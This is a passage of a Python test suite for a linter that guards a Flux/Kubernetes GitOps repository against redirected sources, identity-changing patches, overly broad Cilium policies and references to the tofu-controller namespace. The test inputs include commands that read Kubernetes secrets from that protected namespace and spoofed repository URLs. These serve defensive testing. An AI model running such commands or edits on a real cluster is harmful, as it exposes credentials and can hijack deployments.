                (flux_unit('""'), "a Flux unit at /,"),
                *((flux_unit(path), "a Flux unit at .*, which applies /kubernetes/apps/clusters/ai/") for path in (
                    "/", ".", "./docs/..", "kubernetes/apps/clusters", "./kubernetes/apps/clusters/ai/", "../../kubernetes//apps/clusters/ai",
                    "./docs/../kubernetes/apps/clusters/ai/flux-system", CLUSTER + "../ai")),
                (flux_unit("./docs/zz", "  components: [../../kubernetes/apps/clusters/ai/flux-system]"), "a Flux unit at /kubernetes/apps/cl"),
                (flux_unit("./docs").replace("name: flux-system }", "name: other }").replace("./docs", CLUSTER), "a Flux unit at"),
                (PARENT.replace("Kustomization\nmeta", "GitRepository\nmeta"), "a second definition of the parent GitRepository"),
                ("kind: List\nitems: [%s]" % json.dumps(yaml.safe_load(PARENT)), "items: a second definition of the parent Kustom"),
                ("kind: GitRepository\nspec: { url: 'ssh://git@GitHub.com/CChifor/ailab' }", "a second source of this repository"),
                *(("kind: GitRepository\nspec: { url: '%s' }" % url, "a second source of this repository") for url in (
                    "https://github.com/cchifor/ailab.git#main", "https://github.com/cchifor/ailab?x=y", "https://github.com//cchifor//ailab",
                    "https://github.com/cchifor/./ailab/", "https://github.com/other/../cchifor/ailab", "https://x@github.com/cchifor/%61ilab.git/",
                    "git@github.com:cchifor/ailab.git", "ssh://git@example.invalid:2222/cchifor/ailab.git", "https://example.invalid/mirror/cchifor/ailab")),
                ("- { op: move, from: /spec/name, path: /metadata/name }", "a patch that changes which object an object is"),
                ("- { op: replace, path: /metadata, value: { name: a } }", "a patch that changes which object an object is"),
                ("- { op: copy, from: /spec/name, path: /metadata/name }", "a patch that changes which object an object is"),
                ("- { op: move, from: /metadata/name, path: /spec/name }", "a patch that changes which object an object is"),
                ("- { op: none, path: /metadata/name }", "a patch that changes which object an object is"),
                ("a: |\n  [{\"op\": \"replace\", \"path\": \"/ki\\u006ed\", \"value\": \"b\"}]", "a patch that changes which object an object is"),
                ("patches: [{ path: a.yaml, options: { allowKindChange: true } }]", "a patch that may change which object"),
                *(("patches: [{ target: %s, path: a.yaml }]" % target, "a patch of a Flux object") for target in (
                    "{ kind: Kustomization, name: a }", "{ kind: 'Helm.*' }", "{ name: a }", "{ labelSelector: a=b }", "{ kind: '[' }",
                    "{ kind: '[[:alpha:]]+' }", "{ kind: null }", "{ Kind: HelmRelease }", "{ kind: ConfigMap, Kind: HelmRelease }")),
                ("patches: [{ Target: { kind: GitRepository }, path: a.yaml }]", "a patch of a Flux object"),
                ("patches: [{ target: { kind: GitRepository }, Patch: a }]", "a patch of a Flux object"),
                ("patches: [{ target: { kind: ConfigMap }, Target: { kind: GitRepository }, path: a.yaml }]", "a patch of a Flux object"),
                ("patches: [{ path: a.yaml, Options: { AllowKindChange: true } }]", "a patch that may change which object"),
                ("targets: [{ Select: { kind: OCIRepository }, fieldPaths: [spec.url] }]", "a replacement in a Flux object"),
                ("targets: [{ select: { kind: ConfigMap }, FieldPaths: [kind] }]", "a replacement that changes the kind"),
                ("targets: [{ select: { kind: OCIRepository, name: a }, fieldPaths: [spec.url] }]", "a replacement in a Flux object"),
                ("targets: [{ select: { kind: ConfigMap }, fieldPaths: [data.a, kind] }]", "a replacement that changes the kind"),
                ("targets: [{ select: { kind: ConfigMap }, fieldPaths: ['[apiVersion]'] }]", "a replacement that changes the kind"),
                ("a: { kind: Kustomization, name: flux-system }", "a selector of the parent Kustomization"),
                (flux_unit("./docs"), "a Flux unit outside"), ("kind: List\nitems: [%s]" % json.dumps(yaml.safe_load(flux_unit("./docs"))), "a Flux unit outside"),
                ("a: |\n  kind: Kustomization\n  metadata: { name: other }\n  spec: { suspend: false }", "a Flux unit outside"),
                ("kind: GitRepository\nspec: { include: [{ repository: { name: flux-system } }] }", "a source laid over another"),
                ("- { op: replace, path: /spec/path, value: ./kubernetes/apps/clusters/ai }", "is a directory with the two units"),
                ("kind: List\nitems: [{ kind: Kustomization, spec: { path: /kubernetes/infra/../apps/ } }]",
                 "a Flux unit at /kubernetes/apps/,"),
                (cilium("{}").replace("spec:\n  end", "specs:\n- end"), "a cluster-wide policy"),
                (cilium("{ matchExpressions: [{ key: x, operator: DoesNotExist }] }"), "a cluster-wide policy"),
                (cilium("{ matchLabels: { %s: restricted } }" % label), "a cluster-wide policy"),
                # By exclusion only with BOTH of ours in the list, on the pod's namespace, as NotIn; no namespace term is no bound.
                (cilium("{ matchExpressions: [{ key: app, operator: Exists }] }"), "a cluster-wide policy"),
                (cilium("{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [nibe] }] }"),
                 "a cluster-wide policy"),
                *((cilium("{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [nibe, %s] }] }" % one),
                   r"(?s)a cluster-wide policy.*'%s' names the applier" % one) for one in (NS, WORK)),
                (cilium("{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: In, values: [%s, %s] }] }" % (NS, WORK)),
                 r"(?s)a cluster-wide policy.*names the applier"),
                (cilium("{ matchExpressions: [{ key: app, operator: NotIn, values: [%s, %s] }] }" % (NS, WORK)),
                 r"(?s)a cluster-wide policy.*names the applier"),
                (cilium("{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [%s] }] }" % NS
                        ).replace("[%s]" % NS, "'%s %s'" % (NS, WORK)), "names the applier"),  # one string is no list
                # The exclusion lets the names stand in that term alone: beside it, or as a peer, they still name the applier.
                (cilium("{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [%s, %s] },"
                        " { key: k8s:io.kubernetes.pod.namespace, operator: In, values: [%s] }] }" % (NS, WORK, WORK)),
                 "'%s' names the applier" % WORK),
                (cilium("{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [%s, %s] }] }" % (NS, WORK)
                        ).replace("[{ toEntities: [world] }]", "[{ toEndpoints: [{ matchLabels: { k8s:io.kubernetes.pod.namespace: %s } }] }]" % WORK),
                 "egress.toEndpoints.matchLabels.k8s:io.kubernetes.pod.namespace: '%s' names the applier" % WORK),
                (cilium("{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [%s, %s] }] }" % (NS, WORK)
                        ).replace("spec:\n  end", "specs:\n- endpointSelector: {}\n  egress: [{ toEntities: [world] }]\n- end"),
                 "a cluster-wide policy"),
                (binding().encode("utf-16"), "cannot be read"),
                ("a: &a [*a]", "cannot be read")):
            with self.subTest(text):
                self.assertRegex(self.problems(text), reason)

    def test_what_does_not_is_left_alone(self):
        for text in (flux_unit("./docs"), flux_unit("./kubernetes/apps/tofu"), flux_unit("./kubernetes/apps/clusters/ai2")):
            self.assertEqual(self.problems(text, CLUSTER + "x.yaml"), "")
        for text in (ZZ % "a.yaml", "kind: Kustomization\nresources: [a.yaml]", "sourceRef: { kind: GitRepository, name: flux-system }",
                     "patches: [{ target: { kind: Deployment, name: a }, patch: '- { op: replace, path: /spec/replicas, value: 1 }' }]",
                     "targets: [{ select: { kind: Job, name: a }, fieldPaths: [metadata.name, spec.template.kind] }]",
                     "- { op: test, path: /metadata/name, value: a }", "- { op: copy, from: /metadata/name, path: /spec/name }",
                     "kind: GitRepository\nspec: { url: 'https://github.com/other/ailab' }", "kind: GitRepository\nspec: { url: 'https://github.com/xcchifor/ailab' }",
                     "kind: GitRepository\nspec: { url: 'https://github.com/cchifor/ailab-more' }", binding("other", "other"), "# tf-runner\na: b",
                     binding("system:serviceaccounts:other", "other")):
            with self.subTest(text):
                self.assertEqual(self.problems(text), "")
        for selector in ("{ matchLabels: { io.kubernetes.pod.namespace: other } }",
                         "{ matchLabels: { k8s:io.cilium.k8s.namespace.labels.example/role: other } }",
                         "{ matchExpressions: [{ key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [other, %s, %s] }] }" % (NS, WORK),
                         "{ matchExpressions: [{ key: io.kubernetes.pod.namespace, operator: NotIn, values: [%s, %s] }] }" % (WORK, NS),
                         "{ matchExpressions: [{ key: app, operator: Exists },"
                         " { key: k8s:io.kubernetes.pod.namespace, operator: NotIn, values: [%s, %s] }] }" % (NS, WORK)):
            with self.subTest(selector):
                self.assertEqual(self.problems(cilium(selector)), "")
        # The one policy written in that form today: every namespace but nibe (and ours) is denied the heat pump.
        ccnp = "kubernetes/apps/infrastructure/nibe-operator/heat-pump-egress.yaml"
        self.assertEqual(self.problems((REPO / ccnp).read_bytes(), ccnp), "")
        secret = "kind: Secret\ndata: { a: 'ENC[x]' }\nsops: { mac: 'ENC[y]' }"
        self.assertEqual(self.problems(secret), "")
        self.assertIn("an encrypted value", self.problems(secret.replace("Secret", "ConfigMap")))
        self.assertEqual(self.problems("a: 'ENC[x]'", "ansible/secrets/x.yaml"), "")
        self.assertIn("an encrypted value", self.problems("a: 'ENC[x]'"))

    def test_the_second_applier_names_the_kind_and_never_what_is_ours(self):
        name = SECOND[0] + "x.yaml"
        own = "kind: %s\nmetadata: { name: %s, namespace: %s }\n"
        for text in (own % ("Terraform", "a", "relay-agent-vm") + "spec: { approvePlan: '' }", own % ("HelmRelease", NS, "relay-agent-vm-controller"),
                     binding(namespace="relay-agent-vm"), "dependsOn: [{ name: tofu-controller }]"):
            with self.subTest(text):
                self.assertEqual(self.problems(text, name), "")
                self.assertIn("names the applier", self.problems(text))
        for text, reason in (
                (own % ("Terraform", "a", WORK), "names the applier"), (own % ("RoleBinding", "a", NS), "names the applier"),
                (binding(), "names the applier"), (binding(NS, NS), "names the applier"),
                ("a: \"x == 'system:serviceaccount:tofu-controller:tofu-controller'\"", "names the applier"),
                ("- { op: replace, path: /spec/path, value: ./kubernetes/apps/tofu-controller }", "names the applier"),
                ("kind: Role\nrules: [{ resourceNames: [noop-proof] }]", "names the applier"),
                (cilium("{ matchLabels: { k8s:io.kubernetes.pod.namespace: tofu-controller } }"), "names the applier"),
                ("from: [{ matchExpressions: [{ key: kubernetes.io/metadata.name, operator: In, values: [tofu-controller] }] }]", "names the applier"),
                ("kind: Namespace\nmetadata: { name: tofu-controller }", "a second definition of the applier's namespace"),
                (flux_unit("./docs").replace("name: other", "name: tofu-controller"), "a second definition of the applier's own Kust"),
                (flux_unit(CLUSTER), "a Flux unit at"), (binding("system:authenticated", "a"), "includes the applier's accounts"),
                ("kind: GitRepository\nspec: { url: 'https://github.com/cchifor/ailab' }", "a second source of this repository")):
            with self.subTest(text):
                self.assertRegex(self.problems(text, name), reason)
        for other in (CLUSTER + "relay-agent-iac.yaml.yml", CLUSTER + "relay-agent-iac-sdn.yaml.yml"):  # a file, and no beginning of one
            self.assertIn("names the applier", self.problems(own % ("Terraform", "a", "a") + "spec: { approvePlan: b }", other))
        listed = "a: \"name in [%s\"" % PROTECTS[1]
        self.assertEqual(self.problems(listed, PROTECTS[0]), "")
        for text, where in ((listed, name), (listed.replace(" in ", " != 'tofu-controller-proof' || name in "), PROTECTS[0])):
            self.assertIn("names the applier", self.problems(text, where))
        self.assertEqual(raw_problems(SECOND[-1], b"get terraforms\n"), [])
        self.assertNotEqual(raw_problems(SECOND[-1], b"get terraforms -n tofu-controller-proof\n"), [])
        for text in ("kubectl -n tofu-controller get secrets", "kubectl --namespace=tofu-controller get secrets", "kubectl --namespace 'tofu-controller' get a",
                     "object.metadata.namespace == 'tofu-controller'", "request.namespace != 'tofu-controller'",
                     "object.metadata.namespace in ['a', 'tofu-controller']", "metadata: { namespace: tofu-controller }", '{"targetNamespace": "tofu-controller"}',
                     "NAMESPACE=tofu-controller", 'f(namespace="tofu-controller")', "get secrets --field-selector metadata.namespace=tofu-controller",
                     "http://tofu-controller.tofu-controller.svc:8080", "a.tofu-controller.svc.cluster.local"):
            with self.subTest(text):
                self.assertIn("names the applier", self.problems("a: %s" % json.dumps(text), name))
                self.assertEqual(len(raw_problems(SECOND[-1], text.encode())), 1)
        self.assertEqual(len(raw_problems(SECOND[-1], b'kubectl(["--namespace", "tofu-controller", "get", "secrets"])')), 1)
        for text, reason in (("args: [-n, tofu-controller, get, secrets]", "args: 'tofu-controller' names the applier"), ("args:\n- get\n- --namespace\n- "
                             "tofu-controller", "names the applier"), ("args: [-n, relay-agent-vm-controller, get, tofu-controller]", "^$")):
            with self.subTest(text):
                self.assertRegex(self.problems(text, name), reason)
        for text in ("kubectl -n relay-agent-vm-controller get deployment tofu-controller", "--namespace=tofu-controller-of-another", "namespace: relay-agent-vm",
                     "object.metadata.namespace == 'relay-agent-vm-controller' && object.metadata.name == 'tofu-controller'",
                     "object.metadata.namespace in ['a'] && object.metadata.name in ['tofu-controller']",
                     "http://tofu-controller.relay-agent-vm-controller.svc"):
            with self.subTest(text):
                self.assertEqual((self.problems("a: %s" % json.dumps(text), name), raw_problems(SECOND[-1], text.encode())), ("", []))

    def test_a_file_that_may_name_it_holds_no_object(self):
        for name in NAME_IT:
            self.assertEqual(self.problems("run: tofu-controller", name), "")
            self.assertIn("holds a Kubernetes object", self.problems("a: b\n---\n" + binding(), name))


@functools.lru_cache(maxsize=None)
def copied():
    """One copy of the repository as it is now, with an index of its own, for all the tests that edit one."""
    folder = Path(tempfile.mkdtemp())
    atexit.register(shutil.rmtree, folder, ignore_errors=True)
    copy = folder / "repository"
    for name in repository_files():
        if (ROOT / name).is_file():
            (copy / name).parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(ROOT / name, copy / name)
    index = git(ROOT, "ls-files", "-z", "--stage").stdout
    done = [git(copy, "init", "-q"), git(copy, "update-index", "-z", "--index-info", input=index)]
    assert [d.returncode for d in done] == [0, 0], done
    return copy


class EditedCopy(unittest.TestCase):
    """What the checks above read, in a folder of its own."""

    def setUp(self):
        self.copy = copied()
        places = {name: self.copy / globals()[name].relative_to(ROOT) for name in ("APPS", "TREE", "PROOF", "MODULE", "ROOT_CA")}
        moved = mock.patch.multiple(sys.modules[__name__], ROOT=self.copy, **places)
        moved.start()
        self.addCleanup(moved.stop)

    def index(self, *args):
        done = git(self.copy, "update-index", *args)
        self.assertEqual(done.returncode, 0, done.stderr)

    @contextlib.contextmanager
    def edited(self, edits):
        before = {}
        try:
            for name, old, new in edits:
                path = (ROOT if name.startswith("docs/") else APPS) / name
                if old is LINK:  # as git has it, whatever this file system makes of one
                    before[path] = LINK
                    self.index("--add", "--cacheinfo", "120000,%s,%s" % ("1" * 40, path.relative_to(ROOT).as_posix()))
                    continue
                text = before.setdefault(path, path.read_text(encoding="utf-8") if path.exists() else None) or ""
                self.assertIn(old, text, name)
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(text.replace(old, new, 1) if old else text + new, encoding="utf-8", newline="\n")
            yield
        finally:
            for path, text in before.items():
                if text is LINK:
                    self.index("--force-remove", path.relative_to(ROOT).as_posix())
                elif text is not None:
                    path.write_text(text, encoding="utf-8", newline="\n")
                elif path.exists():
                    path.unlink()


class Refusals(EditedCopy):
    """The checks themselves run against edited copies. None of this needs kustomize."""

    def refusals(self):
        result = unittest.TestResult()
        for case in CHECKS:
            unittest.defaultTestLoader.loadTestsFromTestCase(case).run(result)
        self.assertGreater(result.testsRun, 30)
        self.assertEqual(result.skipped, [])
        return "\n".join("%s\n%s" % found for found in result.failures + result.errors)

    def test_an_unedited_copy_is_accepted(self):
        self.assertEqual(self.refusals(), "")

    def test_each_edit_is_refused_for_what_it_is(self):
        for name, (edits, reason) in EDITS.items():
            with self.subTest(name), self.edited(edits):
                self.assertRegex(self.refusals(), reason)
        self.assertEqual(self.refusals(), "")  # so each edit was judged alone


class Built(EditedCopy):
    """Two units of plain `resources` build to themselves. A build that differs applies what no check has read."""

    def setUp(self):
        super().setUp()
        if kustomize(TREE) is None:
            self.skipTest("no kustomize here; .gitea/workflows/manifests.yaml runs this with manifest-lint's image")

    def problems(self):
        return [p for directory in (TREE, PROOF) for p in build_problems(directory, kustomize(directory))]

    def test_the_build_is_what_the_checks_read(self):
        self.assertEqual(self.problems(), [])

    def test_an_edit_of_the_build_shows(self):
        for name, changed in (("a patch that approves, an image for the breakglass Job", "'Job'(?s:.*)'Terraform'"),
                              ("a patch that lets module code start pods and approve", "'Role', '%s', 'tf-runner'" % WORK),
                              ("a policy that kustomize drops", "'NetworkPolicy', '%s', 'default-deny'" % WORK)):
            with self.subTest(name), self.edited(EDITS[name][0]):
                self.assertRegex("\n".join(self.problems()), changed)


class BuiltInCi(unittest.TestCase):
    def test_the_manifests_workflow_runs_it_with_the_pinned_image(self):
        workflow = yaml.safe_load((REPO / ".gitea/workflows/manifests.yaml").read_text(encoding="utf-8"))
        step, = (s for s in workflow["jobs"]["manifests"]["steps"] if "test_tofu_controller" in s.get("run", ""))
        self.assertEqual({k: v for k, v in step.items() if k != "name"}, {"shell": "bash", "run": (  # no `if`, no `|| true`
            "set -euo pipefail\ncd scripts/tests\n"
            "TOFU_CONTROLLER_KUSTOMIZE=docker python3 -B -m unittest -v test_tofu_controller.Built\n")})


if __name__ == "__main__":
    unittest.main()
